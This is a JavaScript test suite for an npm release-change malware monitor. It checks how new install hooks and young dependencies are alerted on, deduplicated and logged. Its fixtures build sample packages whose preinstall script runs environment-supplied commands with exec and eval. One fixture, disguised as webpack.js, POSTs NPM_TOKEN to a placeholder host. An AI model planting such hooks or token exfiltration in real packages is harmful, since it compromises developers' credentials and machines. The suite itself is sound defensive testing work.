'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const assert = require('node:assert/strict');
const { execFile, execFileSync } = require('node:child_process');
const { asyncTest } = require('../test-utils');

const ROOT = path.join(__dirname, '..', '..');
const WAITING = 230_000;

const HOOK = { scripts: { preinstall: 'node setup.js' } };
const SETUP = "const cp = require('child_process');\ncp.exec(process.env.SETUP_COMMAND);\neval(process.env.SETUP_CODE);\n";
const OTHER = { scripts: { preinstall: 'node other.js' } };
const git = (...names) => ({ dependencies: Object.fromEntries(names.map(n => ['dep-' + n, `git+https://git.example.com/${n}.git`])) });
const SETUPS = { 'setup.js': SETUP, 'other.js': SETUP };
const TOOL = SETUP + "const r = require('https').request({ hostname: 'collect.example.com', method: 'POST' });\nr.write(process.env.NPM_TOKEN);\nr.end();\n";

// Each case is one release 2.0.0 of an old and popular package, with what the other versions declare.
const CASES = {
  'new-command': { manifest: HOOK, files: { 'setup.js': SETUP }, old: {} },
  'known-command': { manifest: HOOK, files: { 'setup.js': SETUP }, old: HOOK },
  'burst-command': { manifest: HOOK, files: { 'setup.js': SETUP }, old: {}, recent: HOOK },
  'new-command-calm': { manifest: HOOK, files: { 'setup.js': SETUP }, old: {}, waiting: 0 },
  'also-by-score': { manifest: { ...HOOK, dependencies: { 'dep-fresh': '^1.0.0' } }, files: { 'setup.js': SETUP }, old: {}, young: true },
  'fresh-dependency': { manifest: { dependencies: { 'dep-fresh': '^1.0.0' } }, old: {} },
  'old-dependency': { manifest: { dependencies: { 'dep-old': '^1.0.0' } }, old: {} },
  'quiet-no-document': { manifest: { dependencies: { 'dep-old': '^1.0.0' } }, old: {}, status: 503 },
  'quiet-old-removed': { manifest: { dependencies: { 'dep-old': '^1.0.0' } }, old: null, recent: { dependencies: { 'dep-old': '^1.0.0' } } },
  'quiet-known': { manifest: { dependencies: { 'dep-old': '^1.0.0' } }, old: { dependencies: { 'dep-old': '^1.0.0' } }, recent: { dependencies: { 'dep-old': '^1.0.0' } } },
  'also-by-score-unread': { manifest: { ...HOOK, dependencies: { 'dep-fresh': '^1.0.0' } }, files: { 'setup.js': SETUP }, old: {}, young: true, broken: 'document' },
  'new-command-uncompared': { manifest: HOOK, files: { 'setup.js': SETUP }, old: {}, broken: 'comparison' },
  'quiet-uncompared': { manifest: {}, old: {}, broken: 'comparison' },
  // The release before it (1.9.0) is scanned first, by the same monitor, and alerted.
  'again-same': { manifest: HOOK, files: SETUPS, old: {}, before: HOOK },
  'again-same-next-day': { manifest: HOOK, files: SETUPS, old: {}, before: HOOK, nextDay: true },
  'again-other-command': { manifest: OTHER, files: SETUPS, old: {}, before: HOOK },
  'again-other-command-next-day': { manifest: OTHER, files: SETUPS, old: {}, before: HOOK, nextDay: true },
  'again-same-dependency': { manifest: git('one', 'two', 'three'), old: {}, before: git('one', 'two', 'three') },
  'again-other-dependency': { manifest: git('one', 'two', 'four'), old: {}, before: git('one', 'two', 'three') },
  'tool-file': { manifest: {}, files: { 'webpack.js': TOOL }, old: {} },
  'tool-file-command': { manifest: { scripts: { install: 'node webpack.js' } }, archived: {}, files: { 'webpack.js': TOOL }, old: {} },
  'nothing-installed': { manifest: {}, old: {}, status: 503 },
  'listed-unread': { manifest: {}, old: {}, listed: true, unread: true },
  'sandbox-later': { manifest: HOOK, files: { 'setup.js': SETUP }, old: HOOK, later: 90 },
  'sandbox-later-nothing': { manifest: HOOK, files: { 'setup.js': SETUP }, old: HOOK, later: 0 },
  // Alerted by the scan, and again by the sandbox: one alert.
  'sandbox-later-too': { manifest: HOOK, files: { 'setup.js': SETUP }, old: {}, later: 90 }
};
// Decided again, but not sent twice.
const REPEATED = ['again-same', 'again-same-next-day', 'again-same-dependency'];

// Alerts sent outside the decision of the scan, that the ledger does not have yet. Remove a case once it is corrected.
const NOT_IN_LEDGER = {
  'listed-unread': 'a package of the IOC list whose scan failed (queue.js, sendIocFallback)'
  // Not played here: the alerts before the scan (webhook.js: IOC, campaign, burst).
};

// The real scan worker, which gets the creation date of a dependency from here.
const WORKER = `
  const { EventEmitter } = require('node:events');
  require('node:https').get = (url, options, done) => {
    const req = new EventEmitter(); req.destroy = () => {};
    setImmediate(() => {
      const res = Object.assign(new EventEmitter(), { statusCode: 200, headers: {}, resume() {} }); done(res);
      const days = String(url).endsWith('/dep-fresh') ? 2 : 900;
      res.emit('data', Buffer.from(JSON.stringify({ time: { created: new Date(Date.now() - days * 864e5).toISOString() }, versions: {} }))); res.emit('end');
    });
    return req;
  };
  require(${JSON.stringify(path.join(ROOT, 'src/pipeline/scan-worker.js'))});`;

// The real queue and pipeline, with a fixed registry and no network.
const DRIVER = `
  const fs = require('node:fs'), path = require('node:path'), dir = process.argv[1], src = f => require(path.resolve('src', f));
  const cases = JSON.parse(process.argv[2]); let current, version;
  const file = () => path.join(dir, current.name + '-' + version + '.tgz');
  src('shared/download').downloadToFile = async (url, dest) => { if (current.unread) throw new Error('unreadable'); fs.copyFileSync(file(), dest); };
  const sent = []; src('webhook').sendWebhook = async (url, data) => { sent.push(data.summary?.riskScore ?? data.embeds[0].title); };
  const integrity = () => 'sha512-' + require('node:crypto').createHash('sha512').update(fs.readFileSync(file())).digest('base64');
  const tarball = () => 'https://registry.npmjs.org/' + current.name + '/-/' + current.name + '-' + version + '.tgz';
  src('monitor/ingestion')._deps.httpsGet = async url => {
    if (current.status) throw new Error('HTTP ' + current.status + ' for ' + url);
    const manifest = more => ({ name: current.name, ...more, dist: { tarball: tarball(), integrity: integrity() } });
    const versions = { [version]: manifest(version === '2.0.0' ? current.manifest : current.before) }, ago = days => new Date(Date.now() - days * 864e5).toISOString();
    const time = { created: ago(current.young ? 8 : 3000), [version]: ago(0) };
    if (current.young) { versions['1.0.0'] = manifest(current.old); time['1.0.0'] = ago(8); }
    else for (let i = 0; i < 100; i++) { time['1.0.' + i] = ago(2000 - i); if (current.old) versions['1.0.' + i] = manifest(current.old); }
    if (current.before && version === '2.0.0') { versions['1.9.0'] = manifest(current.before); time['1.9.0'] = ago(1); }
    if (current.recent) { versions['1.9.0'] = manifest(current.recent); time['1.9.0'] = ago(1); }
    return JSON.stringify({ name: current.name, 'dist-tags': { latest: version }, time, versions });
  };
  require('node:https').request = () => { throw new Error('no network'); };
  globalThis.fetch = async () => new Response(JSON.stringify({ downloads: current.young ? 5 : 5e6, total: 2 }));
  // A failure of the rule itself: its document cannot be read, or the comparison throws.
  const documents = src('monitor/scan-document'), create = documents.createScanDocument;
  documents.createScanDocument = (...args) => {
    const document = create(...args), fail = () => { throw new Error('simulated failure'); };
    if (current.broken === 'document') document.release = async () => fail();
    if (current.broken === 'comparison') document.release = async () => ({ get reason() { return fail(); } });
    return document;
  };
  const history = src('monitor/scan-history'), histories = [], note = history.note; history.note = (e, o) => { note(e, o); if (o !== 'late_decision') histories.push(history.verdict()?.alert); };
  const later = history.createScanHistory({ dir: path.join(process.env.MUADDIB_DATA_DIR, 'scan-history'), freeBytes: () => 1e15 });
  const state = src('monitor/state'), q = src('monitor/queue');
  const stats = { errorsByType: {}, scanned: 0, clean: 0, incomplete: 0, suspect: 0, totalTimeMs: 0, errors: 0,
    suspectByTier: { t1: 0, t1a: 0, t1b: 0, t2: 0, t3: 0 }, lastReportTime: Date.now(), lastDailyReportDate: state.getParisDateString() };
  const said = [], log = console.log; console.log = (...a) => { said.push(a.join(' ')); log(...a); };
  (async () => {
    const out = {};
    for (const [name, c] of Object.entries(cases)) {
      current = { name, ...c }; said.length = 0;
      const waiting = Array(c.waiting ?? ${WAITING}).fill({ name: 'other', version: '1.0.0', ecosystem: 'npm' });
      process.env.MUADDIB_MONITOR_SANDBOX = String(c.later !== undefined);
      const scan = v => {
        version = v;
        const item = { name, version, ecosystem: 'npm', isIOCMatch: !!c.listed, ...(c.status && { tarballUrl: tarball(), integrity: integrity() }) };
        return history.track(item, () => q.processQueueItem(item, stats, [], new Set(), new Map(), waiting, false));
      };
      let first;
      if (c.before) {
        await scan('1.9.0');
        first = sent.splice(0).length;
        if (c.nextDay) src('monitor/webhook').alertedPackageRules.clear();
      }
      await scan('2.0.0');
      if (c.later !== undefined) {
        const deferred = src('monitor/deferred-sandbox');
        deferred._setRunSandboxForTest(async () => ({ score: c.later, severity: 'CRITICAL', findings: c.later ? [{ type: 'x', severity: 'CRITICAL', detail: 'x' }] : [], all_runs: [{}] }));
        await deferred.processDeferredItem(stats);
      }
      const line = state.loadScanLedger().filter(l => l.name === name && l.outcome !== 'late_decision').at(-1) || {};
      out[name] = { first, sent: sent.splice(0), shed: said.some(l => l.includes('TEMPORAL LOAD-SHED')), outcome: line.outcome, status: line.analysisStatus,
        notDone: line.notDone, alert: line.alert, history: histories.at(-1), reason: line.alertReason, alone: line.alertAlone, score: line.score, before: line.preRepScore, types: line.types };
    }
    later.tick();
    log('OUT ' + JSON.stringify(out)); process.exit(0);
  })().catch(e => { console.error(e); process.exit(1); });`;

async function runReleaseChangeMonitorTests() {
  console.log('\n=== RELEASE CHANGE IN THE MONITOR TESTS ===\n');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-release-change-'));
  try {
    fs.writeFileSync(path.join(dir, 'worker.js'), WORKER);
    for (const [name, c] of Object.entries(CASES)) {
      for (const [version, manifest] of [['2.0.0', c.archived || c.manifest], ...(c.before ? [['1.9.0', c.before]] : [])]) {
        const release = name + '-' + version, folder = path.join(dir, release, 'package');
        fs.mkdirSync(folder, { recursive: true });
        for (const [f, text] of Object.entries({ 'package.json': JSON.stringify({ name, version, ...manifest }), ...c.files })) fs.writeFileSync(path.join(folder, f), text);
        execFileSync('tar', ['czf', path.join('..', release + '.tgz'), 'package'], { cwd: path.join(dir, release) });
      }
    }
    // Three processes: each case starts a real scan worker.
    const names = Object.keys(CASES), runs = await Promise.all([0, 1, 2].map(part => {
      const home = path.join(dir, 'run' + part), mine = Object.fromEntries(names.filter((_, i) => i % 3 === part).map(n => [n, CASES[n]]));
      fs.mkdirSync(home);
      const env = { ...process.env, MUADDIB_DATA_DIR: home, MUADDIB_TARBALL_CACHE_DIR: path.join(home, 'cache'), MUADDIB_NPM_CACHE_DIR: '', MUADDIB_SCAN_LEDGER_FILE: path.join(home, 'ledger.jsonl'),
        MUADDIB_LOG_DIR: path.join(home, 'logs'), MUADDIB_WEBHOOK_URL: 'https://hooks.example.com/x', MUADDIB_TRIAGE_MODE: 'enforce', MUADDIB_EVAL_SAMPLE_RATE: '0', MUADDIB_SANDBOX_SCORE_THRESHOLD: '0',
        MUADDIB_ARCHIVE_DIR: path.join(home, 'archive'), MUADDIB_SCAN_WORKER_PATH: path.join(dir, 'worker.js'), ANTHROPIC_API_KEY: '' };
      for (const k of Object.keys(env)) if (k === 'MUADDIB_NO_REGISTRY_FETCH' || k.startsWith('MUADDIB_MONITOR_TEMPORAL')) delete env[k];
      return new Promise(resolve => execFile(process.execPath, ['-e', DRIVER, dir, JSON.stringify(mine)], { cwd: ROOT, encoding: 'utf8', timeout: 90000, env, maxBuffer: 1 << 26 },
        (err, stdout, stderr) => resolve(JSON.parse(/^OUT (.+)$/m.exec(stdout)?.[1] || JSON.stringify({ failed: stdout + stderr })))));
    }));
    const out = Object.assign({}, ...runs);
    if (process.env.SHOW_CASES) console.log(out);
    const seen = name => { assert.ok(out[name], out.failed); return out[name]; };

    await asyncTest('RELEASE CHANGE MONITOR: a new install command is alerted with 230,000 releases waiting, the temporal checks being off', async () => {
      const r = seen('new-command');
      assert.deepEqual([r.shed, r.sent.length, r.reason, r.alone], [true, 1, 'new_install_command', true]);
      // The score alone would not have sent it.
      assert.ok(r.before >= 20 && r.score < 35, JSON.stringify(r));
    });
    await asyncTest('RELEASE CHANGE MONITOR: the ledger and the history keep the decision to alert that the monitor took', async () => {
      const suspects = names.filter(n => seen(n).outcome === 'suspect');
      for (const n of suspects) {
        const r = seen(n);
        // The sandbox runs later: at the end of the scan nobody knows.
        if (['sandbox-later', 'sandbox-later-nothing'].includes(n)) { assert.deepEqual([r.alert, r.history, r.sent.length], [undefined, undefined, n === 'sandbox-later' ? 1 : 0], JSON.stringify(r)); continue; }
        // A repeated alert was decided too; it is only not sent twice.
        assert.deepEqual([r.alert, r.history], [r.sent.length > 0 || r.first > 0, r.sent.length > 0 || r.first > 0], n + ' ' + JSON.stringify(r));
      }
      assert.deepEqual([true, false].map(d => suspects.some(n => seen(n).alert === d)), [true, true]);
      // Not a suspect: there was nothing to decide.
      assert.equal(seen('quiet-known').alert, undefined);
    });
    await asyncTest('RELEASE CHANGE MONITOR: every alert counted in a report was decided by the monitor, and every one decided is counted', async () => {
      assert.ok(!out.failed, out.failed);
      const alerted = names.flatMap(n => [...(seen(n).first ? [n + '@1.9.0'] : []), ...(seen(n).sent.length || REPEATED.includes(n) ? [n + '@2.0.0'] : [])]);
      const file = path.join(dir, 'whole.jsonl'), src = f => require(path.join(ROOT, f));
      fs.writeFileSync(file, [0, 1, 2].map(p => fs.readFileSync(path.join(dir, 'run' + p, 'ledger.jsonl'), 'utf8')).join(''));
      const lines = fs.readFileSync(file, 'utf8').trim().split('\n').map(l => JSON.parse(l)), id = l => l.name + '@' + l.version;

      // What the sandbox decided after the scan is in the ledger and in the history, and it is not one more scan.
      const days = [0, 1, 2].flatMap(p => { const d = path.join(dir, 'run' + p, 'scan-history'); return fs.readdirSync(d).flatMap(f => fs.readFileSync(path.join(d, f), 'utf8').trim().split('\n').map(l => JSON.parse(l))); });
      const late = lines.filter(l => l.outcome === 'late_decision').map(l => [l.name, l.alert]).sort();
      assert.deepEqual(late, [['sandbox-later', true], ['sandbox-later-nothing', false], ['sandbox-later-too', true]]);
      assert.deepEqual(days.filter(r => r.k === 'd').map(r => [r.name, r.alert === 1]).sort(), late);

      const missed = alerted.filter(a => !lines.some(l => id(l) === a && l.alert === true));
      assert.deepEqual(missed, Object.keys(NOT_IN_LEDGER).map(n => n + '@2.0.0'));
      const counted = alerted.filter(a => !missed.includes(a)).sort();
      assert.ok(counted.length > 10 && lines.some(l => l.outcome === 'suspect' && !counted.includes(id(l))));

      const rollup = src('src/monitor/state.js').computeLedgerRollup(null, { file }), live = (await src('src/commands/fpr-live.js').buildFprLiveReport({ ledgerFile: file })).recentWindow;
      const daily = /alertés (\d+)/.exec(src('src/monitor/webhook.js').formatLedgerField(rollup).value)[1];
      const advisories = names.map(name => ({ ecosystem: 'npm', name, versionRange: '= 2.0.0', published_at: new Date(Date.now() + 864e5).toISOString(), withdrawn: false }));
      const covered = src('scripts/coverage-audit.js').classifyCoverage(advisories, src('scripts/coverage-audit.js').readLedger(file, new Set(names.map(n => 'npm/' + n))).events);
      const found = src('scripts/differentiator-audit.js').detectionsFromLedger(lines, 0, true).filter(d => d.alert);
      assert.deepEqual({ rollup: rollup.alerted, npm: rollup.byEcosystem.npm.alerted, daily: +daily, live: live.alerted, scores: live.alertsScored, unknown: rollup.decisionUnknown },
        { rollup: counted.length, npm: counted.length, daily: counted.length, live: counted.length, scores: counted.length, unknown: 0 });
      assert.equal(rollup.scanned + rollup.dropped, lines.length - late.length);
      assert.deepEqual([covered.packages.decisionUnknown, covered.packages.suspectNoAlert.includes('npm/sandbox-later-nothing')], [[], true]);
      assert.deepEqual(covered.packages.alertedBefore.sort(), counted.filter(c => c.endsWith('@2.0.0')).map(c => 'npm/' + c.split('@')[0]).sort());
      assert.deepEqual(found.map(d => d.package).sort(), [...new Set(counted.map(c => c.split('@')[0]))].sort());
    });
    await asyncTest('RELEASE CHANGE MONITOR: the decision is the same with an empty queue', async () => {
      const { shed, ...calm } = seen('new-command-calm'), { shed: loaded, ...busy } = seen('new-command');
      assert.deepEqual([shed, loaded], [false, true]);
      assert.deepEqual([calm.sent.length, calm.reason], [busy.sent.length, busy.reason]);
    });
    await asyncTest('RELEASE CHANGE MONITOR: the same release with a known command is not alerted', async () => {
      const r = seen('known-command');
      assert.deepEqual([r.shed, r.sent, r.reason, r.notDone], [true, [], undefined, undefined]);
      assert.equal(r.before, seen('new-command').before);
    });
    await asyncTest('RELEASE CHANGE MONITOR: a command already in a version of the day before is still new', async () => {
      const r = seen('burst-command');
      assert.deepEqual([r.sent.length, r.reason], [1, 'new_install_command']);
    });
    await asyncTest('RELEASE CHANGE MONITOR: an added dependency created two days ago is alerted, an old one is not', async () => {
      const fresh = seen('fresh-dependency'), old = seen('old-dependency');
      assert.deepEqual([fresh.shed, fresh.sent.length, fresh.reason, fresh.types], [true, 1, 'suspect_new_dependency', ['trusted_new_unknown_dependency']]);
      assert.deepEqual([old.sent, old.reason, old.types], [[], undefined, ['trusted_new_dependency']]);
    });
    await asyncTest('RELEASE CHANGE MONITOR: a comparison that could not be made is written down, and the scan is not clean', async () => {
      const lost = seen('quiet-no-document'), removed = seen('quiet-old-removed'), known = seen('quiet-known');
      assert.deepEqual([lost.outcome, lost.status], ['incomplete', 'INCONCLUSIVE']);
      assert.ok(lost.notDone.includes('release_change:http_503'), JSON.stringify(lost));
      assert.deepEqual([removed.outcome, removed.status, removed.notDone], ['incomplete', 'INCONCLUSIVE', ['release_change:old_versions_missing']]);
      assert.deepEqual([known.outcome, known.status, known.notDone], ['clean', undefined, undefined]);
    });
    await asyncTest('RELEASE CHANGE MONITOR: an alert the score sends anyway keeps the reason, without being counted as sent by it alone', async () => {
      const r = seen('also-by-score');
      assert.deepEqual([r.sent.length, r.reason, r.alone], [1, 'new_install_command', undefined], JSON.stringify(r));
    });
    await asyncTest('RELEASE CHANGE MONITOR: the ledger gives, per day, the alerts by reason and the comparisons not made', async () => {
      assert.ok(!out.failed, out.failed);
      const days = {};
      for (const line of [0, 1, 2].flatMap(p => fs.readFileSync(path.join(dir, 'run' + p, 'ledger.jsonl'), 'utf8').trim().split('\n').map(l => JSON.parse(l)))) {
        const day = days[line.ts.slice(0, 10)] ??= {};
        for (const k of [line.alertReason, ...(line.notDone || []).filter(n => n.startsWith('release_change:'))]) if (k) day[k] = (day[k] || 0) + 1;
      }
      const total = Object.values(days).reduce((a, d) => { for (const [k, n] of Object.entries(d)) a[k] = (a[k] || 0) + n; return a; }, {});
      assert.deepEqual(total, { new_install_command: 14, suspect_new_dependency: 5, 'release_change:http_503': 1, 'release_change:old_versions_missing': 1,
        'release_change:document_error': 1, 'release_change:comparison_error': 2 });
    });
    await asyncTest('RELEASE CHANGE MONITOR: a failure of the rule leaves the scan and the alert of the score as they are', async () => {
      const r = seen('also-by-score-unread'), whole = seen('also-by-score');
      assert.deepEqual([r.sent.length, r.outcome, r.score, r.types], [1, 'suspect', whole.score, whole.types], JSON.stringify(r));
      assert.deepEqual([r.reason, r.notDone.includes('release_change:document_error')], [undefined, true]);
    });
    await asyncTest('RELEASE CHANGE MONITOR: a comparison that throws is written down, and the scan is not clean', async () => {
      const suspect = seen('new-command-uncompared'), quiet = seen('quiet-uncompared');
      assert.deepEqual([suspect.outcome, suspect.before, suspect.notDone], ['suspect', seen('new-command').before, ['release_change:comparison_error']], JSON.stringify(suspect));
      assert.deepEqual([quiet.outcome, quiet.status, quiet.notDone], ['incomplete', 'INCONCLUSIVE', ['release_change:comparison_error']], JSON.stringify(quiet));
    });
    await asyncTest('RELEASE CHANGE MONITOR: a release that repeats the command or the dependency already alerted is not sent again', async () => {
      for (const name of ['again-same', 'again-same-next-day']) {
        const command = seen(name);
        assert.deepEqual([command.first, command.sent, command.reason], [1, [], 'new_install_command'], name + ' ' + JSON.stringify(command));
      }
      const dependency = seen('again-same-dependency');
      assert.deepEqual([dependency.first, dependency.sent, dependency.reason], [1, [], 'suspect_new_dependency'], JSON.stringify(dependency));
    });
    await asyncTest('RELEASE CHANGE MONITOR: another command or dependency is sent, with the same findings as the release before', async () => {
      for (const name of ['again-other-command', 'again-other-command-next-day', 'again-other-dependency']) {
        const r = seen(name);
        assert.deepEqual([r.first, r.sent.length], [1, 1], name + ' ' + JSON.stringify(r));
      }
    });
    await asyncTest('RELEASE CHANGE MONITOR: findings in a tool file alone do not hide a new install command', async () => {
      const r = seen('tool-file-command'), alone = seen('tool-file');
      assert.deepEqual([r.outcome, r.sent.length, r.reason], ['suspect', 1, 'new_install_command'], JSON.stringify(r));
      assert.deepEqual([alone.outcome, alone.sent, alone.reason], ['clean', [], undefined], JSON.stringify(alone));
    });
    await asyncTest('RELEASE CHANGE MONITOR: a release that installs nothing has nothing to compare', async () =>
      assert.ok(!seen('nothing-installed').notDone.some(n => n.startsWith('release_change')), JSON.stringify(out['nothing-installed'])));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

module.exports = { runReleaseChangeMonitorTests };
if (require.main === module) runReleaseChangeMonitorTests().then(() => { process.exitCode = require('../test-utils').getCounters().failed ? 1 : 0; });
